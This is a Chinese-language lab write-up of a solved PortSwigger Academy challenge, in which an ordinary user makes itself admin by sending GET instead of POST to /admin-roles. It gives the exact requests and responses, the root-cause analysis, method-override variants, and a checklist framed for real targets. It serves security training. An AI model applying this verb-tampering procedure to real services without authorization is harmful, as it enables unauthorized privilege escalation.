# Mystery Lab 05：方法级鉴权绕过（Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger Web Security Academy · Mystery challenge |
| 实例 | `0aff008504b6e77880ed9699000500da.web-security-academy.net` |
| 目标 | 普通用户把自己提成管理员 |
| 结果 | **Solved**（`wiener (ADMIN)`，页面 `Congratulations`） |
| 手法 | 把 `POST /admin-roles` 改成 `GET /admin-roles?...` |

## 一、利用链

### 1. 普通用户拿不到后台

```
登录 wiener:peter
GET /admin            → 401
```

### 2. 后台的真实动作是 POST

`/admin` 里的表单（管理员可见）：

```html
<form action='/admin-roles' method='POST'>
  <select name='username'> ... carlos (NORMAL) ... </select>
  <button>Upgrade user</button> / <button>Downgrade user</button>
</form>
```

普通用户直接打这个动作：

```
POST /admin-roles
Content-Type: application/x-www-form-urlencoded

username=wiener&action=upgrade
→ 401 "Unauthorized"
```

### 3. 换成 GET，参数放 query

```
GET /admin-roles?username=wiener&action=upgrade
→ 302  Location: /admin
```

```
GET /admin → 200  6532 字节
面板：carlos (NORMAL) / administrator (ADMIN) / wiener (ADMIN)
首页 → Solved
```

鉴权只挂在 `POST` 上，路由却对 `GET` 同样生效 —— 换个动词就绕过去了。

## 二、判据矩阵

| 请求 | 身份 | 结果 |
|---|---|---|
| `GET /admin` | wiener（普通） | 401 |
| `POST /admin-roles`（body 参数） | wiener（普通） | 401 `Unauthorized` |
| `GET /admin-roles?username=wiener&action=upgrade` | wiener（普通） | **302 → /admin** |
| `GET /admin`（提权后） | wiener（ADMIN） | **200**，面板含 `wiener (ADMIN)` |

## 三、为什么成立

| 环节 | 机制 |
|---|---|
| 鉴权实现 | 拦截器/网关按 `(path, method)` 白名单校验，只给 `POST /admin-roles` 挂了管理员校验 |
| 路由实现 | 控制器方法不限定动词（Spring `@RequestMapping` 不限 method、Express `app.all`、Flask 默认 GET+HEAD…），GET 也进同一个 handler |
| 结果 | 鉴权覆盖的方法集 ⊂ 路由接受的方法集 → 补集就是绕过面 |

同一类问题还有三种变体，实战里一起测：

```
动词：GET / POST / PUT / PATCH / DELETE / HEAD
覆盖：X-HTTP-Method-Override: POST、_method=POST、?method=POST
位置：参数从 body 挪到 query（或反过来），有的框架只校验其中一处
```

## 四、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 普通用户被拒 | `GET /admin` → 401；`POST /admin-roles` → 401 `Unauthorized` |
| E2 | GET 形态通过 | `GET /admin-roles?username=wiener&action=upgrade` → 302 `/admin` |
| E3 | 提权生效 | `GET /admin` → 200，面板显示 `wiener (ADMIN)` |
| E4 | 判分 | 首页 `Solved` / `Congratulations, you solved the lab!` |

证据文件：`runs/_data/m5_method.py`、`m5_panel.py`、`m5_home.html`、`m5_admin.html`。

## 五、可迁移到真实目标

```
① 用低权账号把所有"改权限/改配置/删数据"的写操作抓一遍（Burp 里存成请求）
② 每个请求依次换动词重放，参数位置保持不变：
   POST → GET（参数搬到 query）→ PUT → PATCH → DELETE → HEAD
③ 再看覆盖头：X-HTTP-Method-Override / X-Method-Override / _method
④ 判定标准：状态码从 401/403 变 2xx/3xx，且副作用真实发生（列表里出现变化）
⑤ 别只看 POST 被拒就收工 —— 401 只证明"这个方法被拦"，不证明"这个动作被保护"
```

真实环境里常见于 **网关按 method 配路由策略、后端控制器不限定动词** 的架构；也常见于只给 `POST` 加了 CSRF/权限注解、`GET` 走默认放行的老代码。

## 六、教训

1. **401 只说明这条路被拦，不说明动作受保护**。`POST /admin-roles` 401 的同时，`GET` 同路径 302 成功 —— 方法和路径要分开测。
2. **参数位置要跟着动词一起试**。GET 没有 body，参数必须搬到 query；很多人卡在这一步以为"GET 不行"。
3. **提权后要复查副作用**，不要只看 302。`GET /admin` 200 且面板里出现 `wiener (ADMIN)` 才是硬证据。
4. **表单 action 是最好的路由字典**。`/admin` 面板里的 `<form action='/admin-roles' method='POST'>` 直接给出了路径、参数名和参数值（`upgrade`/`downgrade`）—— 有管理员账号时先登进去把表单全抄下来，比盲猜路径快得多。
